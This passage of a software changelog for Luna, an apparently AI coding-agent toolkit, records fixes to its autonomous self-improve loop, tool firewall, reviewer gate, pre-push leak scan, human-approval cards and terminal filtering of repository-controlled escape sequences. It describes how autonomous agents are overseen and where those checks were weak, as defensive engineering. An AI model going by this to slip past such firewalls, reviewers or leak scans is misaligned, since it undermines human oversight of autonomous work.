  durations such as `90m`. `/away` refuses when `goal-core` is switched off, because nothing would enforce its
  limit. `tests/away-ceiling-smoke.ts`.
- **`luna exec` starts on Windows.** It starts pi's node entry named in the npm `.cmd` shim instead of the shim,
  so a prompt stays one argument. `tests/luna-cli-smoke.ts` (not run on Windows).
- **A provider fallback counts only when the switch worked.** `pi.setModel` returns false without
  credentials; the next fallback is tried and a failure no fallback could take is not retried on the same
  model. `tests/provider-resilience-smoke.ts`.
- **herdr reports an idle session as `done`, not `working`, and writes `parked`** when a ceiling parks the run.
  `tests/herdr-smoke.ts`.
- **The launch screen never shows a failed safety protection as switched off.** An extension is idle only
  through its own `offSwitch` in `extension.json` (`tool-capture` with `PI_KIT_CAPTURE=0`), not any
  environment variable it reads. `tests/launch-screen-smoke.ts`.

- **Undo journal, first-run card and `luna exec`.** A retry of an unfinished `/update` no longer overwrites that update's journal; the undo card warns that later edits to the configuration files are lost; a headless or child session no longer consumes the first-run card; `luna exec` applies the `overrides.json` disable list and refuses a ceiling when `goal-core` is switched off. `tests/luna-cli-smoke.ts`.
- **No compaction warning before a model is chosen.** With nothing configured pi hands out a
  placeholder model (provider and id both `unknown`, window 0), which Luna read as a real model
  with no context window and warned about on every first start. It is now no model; a real model
  that reports no window still warns. `tests/compaction-state-smoke.ts`, `tests/clean-install-smoke.ts`.
- **A plain clone installs.** The installer ran the repository's verify gate for any checkout, and the
  gate cannot run without the development dependencies, so `node packages/core/install.ts` in a fresh
  clone failed. The gate now runs by default only in a development checkout (`node_modules` present)
  and `--verify` opts in elsewhere. `tests/install-marker-smoke.ts`.
- **A failed workflow gate says why, and a run killed mid-way no longer stays "running".** A gate
  that did not pass reported only "did not pass after N loop(s)", which read "after 0 loop(s)" for a
  gate with no retry, and gave the model nothing to act on. The run's error now carries the first 400
  characters of what the gate read (redacted like all run text), says "after N retry loop(s)" only
  when it did loop, and `workflow_run` ends a failed run with the resume line it already gave an
  interrupted one. A SIGKILL, closed terminal or crash left a script or YAML run's state file at
  `running` for ever; at session start an owner-less run (not live in this process, no file touched
  for 5 minutes) is marked `interrupted` and announced once with how to resume it. A live run in
  another session that is quiet for more than 5 minutes can be marked too; it writes its real status
  back at its next save. Autonomous runs have their own supervisor lock and are not touched. Pinned
  by `tests/workflow-recovery-smoke.ts` and `tests/workflow-smoke.ts`; the session-start notice wiring
  is not pinned.
- **Autonomy keeps work it refuses to accept, and an unusable review no longer rejects.** Worker commits
  that diverge from the accepted head or touch paths outside `permissions.writeAreas` were overwritten by
  the next fetch and by the next cycle's workspace reset. They are now kept under `refs/wip/<run>/` in the
  run's `mirror.git` (local, never published, newest five per run kept) and named, with their diffstat, in the next briefing or cycle
  prompt. A reviewer reply with no verdict (error, timeout, no JSON object) used to count as a REJECT, so
  an outage discarded good cycles; a lone JSON verdict object is now accepted inside surrounding prose (several objects, a stray brace or
  an object without the verdict key stay malformed, so an object quoted from the diff is never a verdict),
  the manager model is asked once as a second reviewer (review.json names the model that answered), and if nobody answers the cycle stays current and the run blocks as
  `review-pending` (answer `continue` to review the held head again; no new worker session starts). Only a parsed REJECT rejects. Task reviews in the
  `implement` template behave the same and no longer spend a recovery attempt on an outage. `pi-autonomy doctor --setup` now shows the engine's own complaint when its info cannot be read. Pinned by
  `tests/autonomy-smoke.ts`, `tests/autonomy-selfimprove-smoke.ts`, `tests/autonomy-run-smoke.ts`,
  `tests/autonomy-cli-smoke.ts`.
- **The first `pi` start after an install, an update or a reboot no longer looks hung.** The
  owner-reported slow, silent start was real and had one cause that the earlier measurement missed:
  pi's loader compiles every extension on a cold cache (kept in the temporary directory, so a
  reboot empties it, and every update invalidates it). In a full install with the `pi-lens` and
  `pi-readseek` companions that is 8 to 13 s with a blank terminal, against 0.7 to 1.0 s warm (the
  earlier 370 ms figure had no companions and a warm cache). Nothing waits on the network before
  the first frame. Two changes: an interactive install now loads every extension once at its end
  (offline, with a message), so the first `pi` starts warm (measured 1.3 s on a busy machine
  instead of 7.8 to 9 s); and when a start is cold anyway, one line is printed at about 1.4 s and
  erased at pi's first write, leaving nothing in scrollback. Pinned by `tests/startup-notice-smoke.ts`.
  Numbers and what is still pi's: `docs/control-center.md`, "Startup time".
- **Autonomous runs no longer burn empty cycles when the provider refuses on credit.** The `luna-ux-01`
  run closed cycles 10 to 15 in about 35 s each at $0: every request returned HTTP 402 ("requires
  more credits, or fewer max_tokens"), the session ended without a report, and a report left from an
  earlier cycle made the cycle look complete. Now: worker `maxTokens` is clamped to 32,768 (the
  model asked for up to 943,718, so a low balance failed every call); a provider credit or key-limit
  error parks the run as `blocked` with the provider's message (`provider-limit`); `reportExists`
  ignores a report identical to the one on the branch at cycle start; and the host refuses a merge
  before the review model when the report's `Item:` lines name commits that are not in the cycle's
  diff (only hash-shaped tokens count, so a number or word in a title never blocks a merge). Limit
  detection (402 in a status position only; 429 and rate-limit wording and in-flight retries are
  ignored), the clamp, the commit check and the stale-report predicate are pinned by
  `tests/autonomy-smoke.ts`; the wiring of the report check into a live cycle is not pinned.

### Security

- **`engagement-governance` protects its own data root.** `.pi/engagement/` (audit chain, evidence, findings and
  the rest) is in the gate's own protected paths for write, edit and bash, beside the old `.pi/pentest/`.
  `tests/governance-smoke.ts`.
- **The firewall policy reader fails closed.** `tool-firewall/config.ts` mapped any policy value it
  did not know (a typo in `firewall.json`, a bad `PI_KIT_FIREWALL_PROFILE`) to the weaker `coding`
  policy without a word. An unknown value now selects the strict `engagement` policy, and the
  session start notice and `/firewall` show a warning naming the value; `protected-paths` mirrors
  this. The policy list is one table in `packages/core/shared/profile-names.ts`, shared with the
  installer. `npm run verify` now fails, instead of printing SKIP, when the sources of the
  security-pattern parity check (the governance extension, `secret-guard`, the starter policy) are
  missing, so a rename cannot silently switch the check off. Pinned by
  `tests/profile-rename-smoke.ts`.

## [0.3.0-beta.3]

### Changed

- **The curated `/` menu honours `PI_KIT_ASCII`.** Hidden suggestions still say where a command
  moved (`moved → /menu ▸ Autonomy ▸ Approvals`), but with `PI_KIT_ASCII=1` the launch screen and
  footer already used printable ASCII while the `/` hint kept its Unicode arrow, separator and em
  dash. The hint is now `moved -> /menu > Autonomy > Approvals` (a hub label's arrow is folded
  too, `Plan -> implement -> review`), with ` - ` before the old description, so the hint's own
  glyphs stay printable. A command's own description is unchanged, and default output is
  byte-identical. Pinned by `tests/command-menu-smoke.ts`; `docs/control-center.md` records it.
- **The coverage lane is sharded and its raw reports are merged, cutting PR wall time.** The single
  `coverage` job ran `check:all` sequentially under `NODE_V8_COVERAGE` and took 18 to 27 minutes, the
  slowest remaining pull-request lane. It is now a four-shard matrix using the same deterministic
  split as `verify`; each shard runs one check at a time, keeps its raw V8 data with
  `--coverage-out`, and uploads that data plus the eval transpile cache. A new measure-only
  `coverage-merge` job downloads every shard's artifacts and runs `coverage --report` once, so the
  report is the union of the shards, not a fraction of it. Coverage still has no threshold and
  neither job gates `ci-complete`; the same suite continues to gate through `verify` and
  `pi-compat`. Pinned by `tests/workflow-policy-smoke.ts` and `tests/check-all-npm-smoke.ts`, and
  documented in `docs/ci-security.md`.

- **The launch screen follows the footer's automatic ASCII theme choice.** On the `iso`, `ansi`,
  `tty` and `ascii` theme names the launch screen now draws printable ASCII instead of block art
  and the middle-dot separator, matching the vendored footer. `PI_KIT_ASCII=1` still forces it.
  Pinned by `tests/launch-screen-smoke.ts`; `docs/status-bar-and-costs.md` records the shared
  choice.
- **The `/workflows` panel sizes its columns in display width.** The phase title, agent id and
  model, and run name columns were measured with `String.prototype.length`, so a long title, id or
  model pushed done/total, tokens, elapsed and status off the row, and a wide glyph (`阶段 🚀`)
  counted as fewer columns than it draws. They are now measured and cut with `visibleWidth` (one
  `cell()` helper, ellipsis on cut) and the columns stay aligned; the whole-line clamp is unchanged.
  Pinned by `tests/workflow-panel-smoke.ts` (long and wide text at 68, 80 and 100 columns);
  `docs/workflows.md` records it.
- **One hidden-character filter and one-line rule replaces four hand-written copies.** The class
  `/[\p{Cf}\p{Cc}\p{Default_Ignorable_Code_Point}]/gu` and the one-line logic were repeated in
  the control centre hub, the `/autonomy` footer, the vendored subagent run query and the autonomy
  notebook, so a fix to one had to be made in each. They now live once in
  `packages/core/shared/visible-text.ts` (`HIDDEN_CHARS`, `isHiddenChar`, `stripHiddenChars`,
  `oneVisibleLine`); the control centre, `autonomy-run` and subagent hold generated copies, and the
  autonomy CLI, store and notebook import the source. Behaviour is unchanged: the notebook still
  keeps tab and newline in `state`, the hub still strips pi-tui sequences first and caps at 500
  code points, and the subagent query still caps at 400. Pinned by
  `tests/control-center-smoke.ts` (bidi override, 600-code-point cap, one class literal) and
  `tests/autonomy-notebook-smoke.ts`.
- **The `coverage` CI job no longer gates, and has more time.** Draft PR #72 (`integration/luna` to
  `main`) went red on one job: `coverage` hit its 30-minute `timeout-minutes` on a slow runner and
  was cancelled, and `ci-complete` failed because it needed it. The same commit had taken 19 minutes
  and passed on the previous pull request; recent runs took 18 to 27 minutes. `coverage` measures and
  never gated on a threshold, and the same suite already gates through the `verify` shards, so
  `ci-complete` no longer needs it and its `timeout-minutes` is 45. `tests/workflow-policy-smoke.ts`
  names the one measure-only job, refuses to let `ci-complete` need it again or let its timeout fall
  below 40, requires the exempt job to really run coverage, and still requires every other job in
  `needs`; its job-header check now also sees a header with a trailing comment. The repository ruleset
  is unchanged: it requires only `ci-complete`. Not covered: a release run calls the whole of `ci.yml`,
  so a failed `coverage` job still stops a release (`docs/ci-security.md`).
- **The update notice names the branch it counts against.** The line `trunk is N commits ahead — /update
  channel next` counted commits on `main`, while the `trunk` channel follows `integration/luna`, so the
  word meant two different branches. It now reads `main is N commits ahead — /update channel next`; the
  suggested command is unchanged. Pinned by `tests/update-notice-smoke.ts` (`smoke:update-notice`).
- **The brand smoke now walks the whole repository.** `tests/brand-smoke.ts` scans every text file
  under `WORKSPACE_ROOT`, skipping only the generated, vendored and historical trees and files it
  documents (`node_modules`, `.git`, `dist`, `site`, `.pi`, the top-level `autonomy/` records) and
  its documented allowances, and `docs/branding.md` now records the internal temp-directory prefixes
  in `packages/core/build-npm.ts` and `packages/core/pack-check.ts` and the skipped trees
  (`npm run smoke:brand`).

- **The kit's TUI overlays frame themselves and dim the transcript.** The `/` menu hub and the
  `/workflows` panel draw a theme-coloured rounded border around their overlay and dim the chat
  behind it (`packages/extensions/src/control-center/overlay-frame.ts`, copied byte-identically to
  `packages/extensions/third_party/subagent/overlay-frame.ts`; `npm run smoke:control-center` and
  `npm run smoke:workflow-panel`).
- **The branding page lists every deliberate identity.** `docs/branding.md` records the npm names,
  bin names, `PI_SYSTEM_*` variables, install paths, symbol and urn ids, compose/container names,
  capability id, TLS organisation, legacy sources and CHANGELOG history that stay deliberately
  unchanged, and `tests/brand-smoke.ts` removes those allowed identities per line and fails with
  `file:line` for anything left (`npm run smoke:brand`; see `docs/branding.md`).
- **The remaining user-facing prose says Luna.** The `/update` status and step labels, the
  session-helper notices, the installer and uninstaller banners, and the remote-control and
  web-console hints now display Luna, as do the remaining comments; every external identity
  (npm and bin names, `PI_SYSTEM_*` variables, install paths, compose names, symbol and urn ids)
  is unchanged (`npm run smoke:brand`; see `docs/branding.md`).

### Added

- **`pi-autonomy inbox` records owner decisions and settles expired cards into their default.**
  `control/inbox.json` holds cards with a question, recommended default, deadline and optional
  steward-board item. Every read settles past-due cards with `via: "deadline"` and the default text,
  or records an answer with `via: "answer"`, then unblocks the linked board item from `blocked` to
  `ready`; an unanswered card before its deadline leaves the item blocked, and a recorded outcome is
  never rewritten. The command is self-improve only and record-only. Pinned by
  `tests/autonomy-inbox-smoke.ts` (`smoke:autonomy-inbox`).

- **Dated eval baselines.** `node packages/core/eval/baseline.ts --write` records the offline fixture
  suite's success rate, per-category counts and a chars/4 token estimate as
  `packages/core/eval/baselines/YYYY-MM-DD.json`, and `--check` fails when the newest baseline is
  missing, malformed, or older than 7 days (age from the dated name, not mtime). Pinned by
  `tests/eval-baseline-smoke.ts` (`smoke:eval-baseline`).

### Fixed

- **The container MCP servers no longer lock vulnerable `hono` packages.** The `governance` and
  `memory-mcp` servers under `packages/container/mcp-servers/` locked `@hono/node-server` 2.1.5
  (GHSA-jpvv-r467-5p4w, GHSA-qv5m-9pm6-hqp3; fixed in 2.1.6) and `hono` 4.13.13 (GHSA-3gg2-335m-rxc6,
  GHSA-h7mg-cq63-vhpq, GHSA-4m76-xfj5-7975; fixed in 4.13.16), both transitive. Both lockfiles now
  resolve `@hono/node-server` 2.1.8 and `hono` 4.13.18 within the existing ranges; no direct dependency
  changed. The `osv-scanner` CI job pins this.
- **The status bar and the todo checklist no longer print repository-controlled text as written.**
  A `TODO.md` item and a branch from `.git/HEAD` reached the terminal verbatim, so an OSC 52
  sequence, `ESC[2J`, a C1 CSI or a bidi override in either was executed by the terminal. The todo
  item text, branch, project/cwd text and session name now pass through the kit's `oneVisibleLine`
  (`third_party/custom-footer/shared/visible-text.ts`, a `gen-shared` copy of
  `packages/core/shared/visible-text.ts`) before layout and width fitting, in both the bar and
  `/footer status`; the theme's own SGR colour sequences are added afterwards and are unchanged.
  Pinned by `tests/status-bar-smoke.ts` (`hidesControlCharactersInRepositoryText`).

- **The workflow panel falls back to the list when the open run is pruned.** `wf-panel.ts` decided
  the run view from `view` alone, so `RunRegistry.prune()` could drop an open run and leave
  `render()` showing the list body while `footer()` still showed the run legend and the first `↓`
  was consumed by the run view's missing-run fallback instead of moving the list cursor. A new
  `inRun()` (view is `run` and the run is still in the registry) now drives `press()`, `footer()`
  and `render()`; `view` and an open save/stop confirm keep their state. Pinned by
  `tests/workflow-panel-smoke.ts`.

- `node packages/core/journal.ts` no longer checks for `autonomy/JOURNAL.md` and then writes it
  with a plain write. It reads the file once and replaces it through the safe write helper, so a
  committed symbolic link there is refused, and a cycle directory name that could forge a second
  journal line is refused before anything is written (`tests/docs-smoke.ts`).
- `/workflows` and `workflow_status` no longer print an autonomy worker's blocker question, options,
  task titles or last error as written: control, format and bidirectional characters are removed,
  the text is one line and it is capped (`tests/run-query-smoke.ts`). `pi-autonomy inbox --run`
  takes the board lock for its writes, and the in-process autonomy CLI uses the gate slots of the
  state home it was given.
- **A second publish-blocked answer no longer wedges the run on a deleted cycle tag.** The reset that
  an answer triggers deletes every run tag that is not an ancestor of the published head and marks
  those cycles `discarded`, but the next cycle start still named `refs/tags/<prefix>cycle-NN` of the
  last cycle whenever that cycle was unmerged. After an answer cycle that failed its gate and was
  refused again, the second answer deleted that cycle's tag, `git bundle create` failed on the missing
  ref (`git bundle failed: fatal: ambiguous argument`) and every later answer repeated the error. The
  cycle start now names a tag only for a cycle that was not discarded, so the run starts the next
  cycle. Pinned by `tests/autonomy-selfimprove-smoke.ts`.
- **Two pages no longer point at material this repository does not carry.** `docs/structured-output.md`
  named the removed `packages/role-runner` as the home of the result validator and said a test pins the
  vendored copy byte for byte against it; the validator is `packages/extensions/third_party/subagent/schema.ts`,
  and the comparison runs only where the upstream source exists, which the page now says. `docs/autonomy-gate.md`
  linked a specification file that is not in the tree. A mechanical scan of 97 pages found no other
  `npm run` script, test file or linked page that does not exist.

- **The context sieve charges its hidden-message framing to the message budget.** The header, the block
  separator and the optional "still current" line were outside the budget, so the injected message could
  exceed it (about 40% on a 50-token budget) and `sieve-budget.json` under-reported it. The whole message is
  now bounded: the still-current line names only the ids that fit, a budget smaller than the framing injects
  nothing, and `message.tokens` records the injected content (`tests/context-budget-smoke.ts`).
- **`/footer` and `/tips` no longer erase the other settings in `<agent dir>/pi-kit/ui.json`.**
  Saving wrote a six-field projection of the status bar's settings over the whole file, dropping
  `hubKey`, `commandMenu`, `pinnedCommands`, `hiddenCommands`, `launchScreen` and `reducedMotion`
  that the hub and launch screen keep there. Their own keys are now merged over the existing object
  (and `ascii` is removed when it is off) so the foreign keys survive; pinned by
  `npm run smoke:status-bar`.

- **A publish-blocked operator answer now resumes publication instead of re-parking forever.** The
  cycle-10 fix let the answer run one more cycle, but publication is fast-forward only and the leak
  scan reads the whole pushed range, so removing the identifier in a later commit still left the
  refused commit in range and the run parked again with the same question. Answering the question now
  rolls the local integration branch back to the last published head (discarding the
  merged-but-unpublished cycles; their `cycle-NN` tags are dropped) before the answer's cycle runs, and
  `publishNow` clears the blocker and the unpublished count only on a real push. Pinned by
  `tests/autonomy-selfimprove-smoke.ts`.
- **An attended `ask_human` question waits behind workflow approval cards.** Run cards do not
  take the shared input hold because the broker allows two open prompts per run; the question
  previously opened over them and could take an unintended first-option answer. It now waits for
  the last run card to close, sharing its timeout and abort signal with that wait, and still fails
  closed if another card opens at the handoff (`tests/firewall-overlay-queue-smoke.ts`).
- **Stopping after a blocked publication now ends the self-improve run.** The supervisor previously
  consumed the answer to the pre-push leak scan question and started another cycle even when the
  operator chose "Stop the run" or denied it. Those answers now take the final acceptance path with
  reason `publish_blocked_stopped`; a resume answer still permits exactly one cycle before another
  refusal parks the run. Pinned by `tests/autonomy-selfimprove-smoke.ts` and
  `tests/autonomy-lifecycle-smoke.ts`.
- **Dated eval baselines refuse future records and linked write targets.** `--check` now fails
  closed when the newest record is dated after today UTC, and `--write --date` refuses a future
  date before running the fixture suite. Baseline writes use the guarded atomic writer, so a
  linked output directory or record cannot redirect a write outside its trusted root. Pinned by
  `tests/eval-baseline-smoke.ts` (`smoke:eval-baseline`).

- **A declared-outputs step now names the file it must write.** `runStep` built the subagent's
  `task` from `step.task` and passed only a generic `BLACKBOARD_NOTE` as the appended system prompt,
  so a step declaring `outputs: [report.md]` never learned the path it had to write. The subagent
  finished, the executor found the file absent, and the step failed after its tokens were already
  spent (`step <id> failed: declared output(s) not written in <runDir>: report.md`); a gated review
  step then never ran and the parent redid the review by hand. The task now ends with a
  `## Required output` block naming each declared file by its absolute path and stating the step
  fails if that exact file is absent, and the failure message names the absolute paths too. Pinned
  by `tests/workflow-smoke.ts` and `tests/workflow-plan-smoke.ts`.

- **A publication the pre-push leak scan refuses no longer lets the run cycle on.** `publishNow` in
  the self-improve template caught every error, stored `selfImprove.publishBlocker` and returned;
  nothing read it, so a leak-scan refusal was logged once and the supervisor kept merging and
  leaving cycles unpublished, with the run status showing no blocker. The blocker is now counted
  (`selfImprove.publishBlockedCycles`, reset by a successful publish), shown by `pi-autonomy status`
  (`selfImprove.publishBlocker`/`selfImprove.unpublished` in `--json`, a `publication BLOCKED` line
  in the text), carried into the next cycle's prompt (the refused commit and location, locations
  only, and the instruction to remove the identifier first), and after two merged-but-unpublished
  cycles (an intervening non-merged cycle does not reset the count), the host stops the run in
  `blocked` with an operator question. Pinned by
  `tests/autonomy-selfimprove-smoke.ts`; the leak scan and its patterns are unchanged.
- **A non-run human-console card holds input while it is open (V-02).** The console checked the
  shared input-owner registry but never registered a hold, so two child requests written in one poll
  opened two cards and the second took focus from the first. A non-run card now holds input and a
  sibling waits for the next poll; an interactive `ask_human` card holds input the same way, so a
  console card cannot open over it. A workflow run's approval card is the exception: the run broker
  allows two outstanding prompts per run, so those cards keep their two slots and a non-run request
  waits behind them. The notices name the open card rather than a process. Pinned by
  `tests/firewall-overlay-queue-smoke.ts` and `tests/firewall-workflow-approvals-smoke.ts`.
- **Framed overlays size their inner content and forward the mouse.** The hub's frame laid its
  child out four cells wider than the drawn area and dropped pointer events, so content wrapped
  or clipped and the list could not be clicked; a hidden command shorter than four characters
  (`/kit`) never reappeared in the curated `/` menu. Both are fixed and pinned by
  `npm run smoke:control-center` and `npm run smoke:command-menu`.

- **CPU-bound smoke timing bounds fail on a busy host no longer.** The smoke guards measured
  wall-clock time (`performance.now` / `Date.now`), which includes time the process spent
  descheduled; under load wall time inflated ~4–9x and correct code failed its own linear-time
  bound. They now measure CPU time (`process.cpuUsage()` user + system, best of three) through
  `tests/timing.ts`, keeping every original budget. CPU time ignores host load, but a quadratic
  or catastrophically backtracking rule still blows the budget because its work explodes; a
  self-test in `tests/firewall-gate-smoke.ts` proves that with `/^(a+)+$/`.
  `tests/timing-load-check.ts` runs every changed smoke five times under full CPU load. Converted:
  `firewall-gate-smoke`, `redaction-corpus-smoke`, `workflow-redaction-smoke`, `save-smoke`,
  `tool-firewall-smoke`, `workflow-plan-smoke`, `skill-routing-smoke` and `compress-smoke`.
  Under the same load the load-check surfaced the same defect in the skill-router's `re:` trigger
  guard: `node:vm`'s 50 ms timeout is wall clock, so a busy host switched off triggers that used
  almost no CPU and made `skill-routing-smoke` fail. The guard in
  `packages/extensions/src/skill-router/match.ts` now decides on the same 50 ms CPU-time budget
  (with a wall-clock cap only to interrupt a runaway match, and one retry for a descheduled fast
  regex), so host load is ignored while catastrophic backtracking is still stopped.

- **Residual smoke timing guards still measured wall-clock time, or were too noisy under load.**
  Two findings from the PG-51 load check. (1) Three more CPU-bound guards cycle 07 did not cover
  measured wall-clock time: the V8 regex-compile cap and the over-long-value early refusal in
  `tests/workflow-structured-smoke.ts`, `scanSecrets` on 200 KB in `tests/tool-capture-smoke.ts`,
  and `targetOf` plus the in-process `tool_call`/`tool_result` hooks on 200 KB in
  `tests/trace-ledger-bound-smoke.ts`. They now use `assertCpuWithin` / `cpuMs` from
  `tests/timing.ts` with every budget unchanged (500, 50, 200, 200, 400 ms), and all three are
  added to `tests/timing-load-check.ts` (11 smokes x 5 = 55 runs). The `scriptBody` guard in
  `tests/workflow-sandbox-smoke.ts` is also converted (budget 1000 ms) but that smoke is left out
  of the load run: it asserts on the sandbox's own wall-clock watchdogs (a `sliceMs` deadline
  racing a 10 s `idleMs` host watchdog and a `Date.now() - t < 10_000` busy-loop hang guard), which
  a saturated host genuinely cannot satisfy, and no CPU-time conversion can express a hang guard.
  The two `validateSchema` cut-off bounds in `workflow-structured-smoke.ts` likewise stay wall
  clock because they measure a `node:vm` timeout and a `Date.now()` deadline. (2)
  `tests/workflow-redaction-smoke.ts` already measured CPU time, but its 4x-scaling ratio guard
  still read as quadratic (~11x to ~20x) about one run in five under load. `process.cpuUsage()`
  is process-wide, so it charged the V8 concurrent-marking/compilation helper threads — which a
  saturated host keeps busy — to every measurement window. `cpuMs()` now uses
  `process.threadCpuUsage()`, the calling thread only (available since Node 22.13, engines is
  >=22.19); the guarded work runs on the main thread, so this is the honest measure. A residual
  main-thread GC spike can still touch several samples in a row, so the helper takes best of nine
  and warms both input sizes; the 10x bound is unchanged. The rule is stated in the `tests/timing.ts`
  header.

- Pentest governance refuses a human-console approval request when a committed workspace link
  redirects its path, records the refusal and blocks the action. Its default data directories
  also use the workspace safe-write helper, and a link below an operator-set `PENTEST_DATA_ROOT`
  is refused as well (`tests/governance-smoke.ts`).
- Piped `rg` and grep-family searches no longer treat a recognised search pattern as a secret
  path. File operands, pattern files and ambiguous shell commands retain the full secret scan
  (`tests/secret-guard-smoke.ts`, `tests/firewall-benign-corpus.ts`).
- **The `/workflows` panel keeps its selection and fits short terminals.** The list cursor was a positional index while the registry lists newest first, so a run started or pruned while the panel was open shifted the highlight and Enter, `x`, `p` or `s` acted on a different run; the panel now tracks the selected run id and restores the cursor by id. On terminals shorter than its fixed rules and footer block the panel also rendered past the overlay's height cap: the list and confirm views are budgeted after the fixed rows, the confirm hint and spacer are dropped before the question, and a last-resort clamp keeps the bottom rule. Pinned by `npm run smoke:workflow-panel`; `docs/workflows.md` states the selection and short-terminal behaviour.

- **The `/` menu Security page shows the effective level, not the combined main-row string.** The Effective row printed `guarded (requested balanced)`, duplicating the requested level and contradicting `docs/control-center.md`; it now reads the raw effective value (`guarded`) while the main Security row keeps the combined string. Pinned by `npm run smoke:control-center`.

- **The todo checklist is re-cut at the width pi passes.** `updateTodoWidget` measured `process.stdout.columns` once at mount and mounted a `string[]`, so a terminal resize or an early mount left long items wrapped; it now mounts a component whose `render(width)` re-renders `renderTodoWidget`. Pinned by `npm run smoke:status-bar` and `npm run smoke:tui-layout`.

- **The `/remote` pairing panel wraps by terminal columns.** `wrap()` compared `String#length` and sliced by code units, so a CJK fingerprint word rendered a 22-column line on a 20-column terminal; it now measures with pi-tui's `visibleWidth` and cuts with `sliceByColumn(..., true)`, keeping grapheme clusters and wide characters whole. A wide grapheme that does not fit the continuation indent now moves whole to the next line instead of being dropped with the rest of the word. Pinned by `npm run smoke:tui-layout` and `npm run smoke:remote-control`; `docs/remote-control.md` says lines are measured in columns and that a wrap keeps the remainder.

- **The `/` menu hub removes every control and format character from what it displays.** The header strip, page titles and informational rows removed only pi-tui's colour/cursor CSI, OSC and APC, so an alternate-screen sequence, a reset, a C1 CSI or a bidi override could still reach the terminal, and a repository-controlled title was unbounded. One local display filter now removes every `Cc`, `Cf` and `Default_Ignorable_Code_Point` character after the pi-tui strip and caps the result at 500 characters; it covers the header, page titles, Doctor/Security/Help rows and typed commands. Pinned by `npm run smoke:control-center`; `docs/control-center.md` states the filter and bound.

- **The owner inbox refuses a deadline it cannot read the same way on every host, and never records a decision it was not given.** A card deadline was validated with `Date.parse` alone, so an offset-less value was read in the host's local time; it now needs the same strict ISO timestamp with `Z` or an explicit offset that `lib/board.ts` uses. An uploaded file may no longer carry `answer` or `outcome`, `--answer` on a card that already has an outcome is refused with the card id instead of exiting 0, and the text listing collapses card text to one visible line. Pinned by `npm run smoke:autonomy-inbox`; `docs/autonomy.md` states the format and refusals.

- **The footer's working line clips tool phrases as graphemes and follows the automatic ASCII theme.** `toolPhrase` sliced by code units, so an emoji at the 40-column boundary became a lone surrogate and an ASCII result could reach 42 columns; an ISO/ANSI/TTY theme also kept the Unicode ellipsis because the tool handler passed only `settings.ascii`. It now cuts with `truncateDisplay` and resolves the effective ASCII flag through `footerGlyphs(theme, settings.ascii)`. The same pass makes `shortCwd` take the glyph set's ellipsis, so ASCII mode shortens a deep cwd with `...`. Pinned by `npm run smoke:tui-layout` and `npm run smoke:status-bar`.

- **The status bar and todo checklist cut their text in terminal columns.** The status bar's cut helpers passed the default U+2026 even when ASCII mode selected the glyph set's `...`, and the todo checklist was rendered without a width, so long items wrapped; both now cut with the footer's grapheme-aware, column-measured truncation and use the glyph set's ellipsis. Pinned by `npm run smoke:tui-layout`.

- **Footer and todo width measurement matches pi-tui for VS16/keycap emoji and tabs.** `width.ts` counted a cluster containing `U+FE0F` or `U+20E3` as one column where pi-tui's `visibleWidth` counts two, and a tab as zero where pi-tui counts three, so a heart or keycap in a todo, cwd, session name or status chip overflowed the bar and let pi-tui wrap it. The measurement now promotes those clusters to two and counts a tab as three; `tests/tui-layout-smoke.ts` also checks every line with pi-tui's own `visibleWidth`. Pinned by `npm run smoke:tui-layout`.

- **The pause and question cards wait for an open workflow approval card.** The resume question after a paused run and an `ask_human` question gated only on the shared input owner, which deliberately does not see workflow-run approval cards because the run broker allows two per run. While the second run card was still open, the newer card could stack on it and take the keyboard. Both now wait for the console's run-card counter within their own timeout, re-check before showing, and fail closed at the deadline (the run stays paused; the question times out); one notice names the card they are waiting behind. Run cards still take no shared hold, so two still open together. Pinned by `npm run smoke:firewall-workflow-approvals` and `npm run smoke:firewall-overlay-queue`; `docs/security.md` states the wait.

## [0.3.0-beta.2]

### Fixed

- **Calls a workflow script sends as it returns never start.** `agent("a"); agent("b"); return 1`
  sends the calls and the return in one slice of the script. The runner wrote each line as it was
  made, so whether the host started the calls before it read the return depended on how the pipe
  split the writes: on the CI runners all three started (and were killed), failing
  `smoke:workflow-hooks` on `main` and in the v0.3.0-beta.1 release gate. The runner now ends a
  slice that made calls with a `turn` line, and the host starts a slice's calls only when it reads
  one; a slice that returns sends `done` instead, so its calls are cancelled with the script and
  are not started, charged or counted (`tests/workflow-sandbox-smoke.ts`,
  `tests/workflow-hooks-smoke.ts`).

## [0.3.0-beta.1]

### Changed

- **The improver plans its items.** The autonomy cycle prompt sends each item through an inline
  `workflow_run {steps}` plan, an implementer then a reviewer gated with `max_loops` 1 (worst case 4),
  and lets review send scouts as one parallel plan; at the default contract effort one request's plans
  may launch 8 agents, and the rest or any refused plan fall back to `subagent`, with a
  `Workflow: refused <reason>` report line. Host gate, review and containment are unchanged
  (`docs/autonomy.md`, `tests/autonomy-selfimprove-smoke.ts`, `tests/firewall-unattended-smoke.ts`).
- **The delegation surfaces teach plans.** E5 now plans substantial work as a small inline
  `workflow_run` plan by default and keeps the trivial rule for one step, one file and one check; it
  grants no tool, tier or firewall authority. The workflow card (1,183 characters) teaches when to
  plan, roles and skills, success and failure, bounded gate loops and `expand`. Standing mode drops
  its per-call rule. The `workflow-authoring` skill leads with inline plans and moves the full script
  API to `references/scripts.md`; `agent-orchestration` drops `delegator`, `chain`, `subagent_status`,
  `subagent_stop` and `/subagents`. `docs/workflows.md` gains four plan examples, each compiled by
  the smoke (`docs/workflows.md`, `docs/script-workflows.md`, `tests/workflow-strategy-smoke.ts`,
  `tests/workflow-plan-smoke.ts`).
- **A smaller delegation surface.** `subagent` keeps single and parallel mode; `chain` mode and the
  ignored `confirmProjectAgents` parameter are removed, since `workflow_run` covers chains. The
  `delegator` kit role is removed, and subagents nest one level by default (`DEFAULT_MAX_DEPTH` is 1;
  `PI_KIT_SUBAGENT_MAX_DEPTH=2` restores a second level). `/subagents`, `/subagent-stop`, `/reflect`
  and `/recover` are removed: use `workflow_status`, `workflow_control`, `/workflows` and a bare
  `/boost`. The delegation tool text drops from 6,266 to 4,730 characters, measured by the
  `smoke:eval-footprint` meter on the merge base and here (`docs/agent-orchestration.md`, `tests/subagent-roles-isolation-smoke.ts`,
  `tests/run-query-smoke.ts`).
- **One query and one control surface for every run.** `workflow_status` lists and shows script,
  YAML and background subagent runs, finished ones too, and a step's id still shows its log.
  `workflow_control` stops a background subagent by id, or everything with `all: true`.
  `subagent_status` and `subagent_stop` are removed, with their entries in both policy files.
  Bare `/workflows` now lists runs instead of opening the panel; the panel is `/workflows panel [id]`,
  and `/workflows <run-id>` is now `/workflows status <id>`. `/workflow` is an alias of the same
